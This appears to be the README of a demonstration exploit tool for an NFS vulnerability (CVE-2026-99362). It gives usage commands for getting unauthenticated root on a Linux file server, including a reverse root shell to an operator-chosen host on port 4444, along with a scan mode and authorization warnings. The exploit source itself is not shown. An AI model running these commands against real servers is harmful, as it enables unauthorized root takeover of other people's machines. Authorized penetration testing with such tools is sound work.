# NFS2ROOT — CVE-2026-99362

A demonstration tool that takes **root** on a Linux file server vulnerable to
the NFS bug **CVE-2026-99362**, with no account and no password.

> Use it only on machines you are authorized to test.

## What it does

- connects to the server's NFS service (port 2049);
- exploits the bug to run a command as root;
- gives you either an **interactive root shell** or a simple **proof file**
  (`uid=0`);
- in `scan` mode, only checks whether the server is vulnerable, without
  attempting to get root.

Tested on Debian 11. It takes a few seconds to a minute.

## Run it

Requirements: Python 3 on your machine, the server's port 2049 reachable, and
an exported NFS directory that is writable (default `/srv/nfs/shared`).

### Interactive root shell

```sh
./nfs2root.py <server> --shell-host <your-ip> --shell-port 4444
```

Replace `<server>` with the target address and `<your-ip>` with an address the
target can reach. The shell opens directly in your terminal: you do not need
`nc`, and you should not start anything yourself on port 4444.

### Root proof (no shell)

```sh
./nfs2root.py <server>
```

Prints a large `EXPLOIT COMPLETE / ROOT` banner with `uid=0(root)`.

### Check whether the server is vulnerable

```sh
./nfs2root.py <server> scan
```

### If the server exports a different directory

```sh
./nfs2root.py <server> --export /path/on/the/server
```

This is the path as the server sees it (for example `/export/nfs`), not where
you mounted it locally. The tool drops its helper there and reads the proof
back from the same place.

`--help` lists the few useful options; `--verbose` shows the details.

## Result

A successful run looks like this:

```
EXPLOIT COMPLETE
ROOT
uid=0(root) ...
```

If it fails, the tool says so clearly and stops.

## Warning

Authorized testing only. Exploitation can crash the target server: use a test
machine, not production.
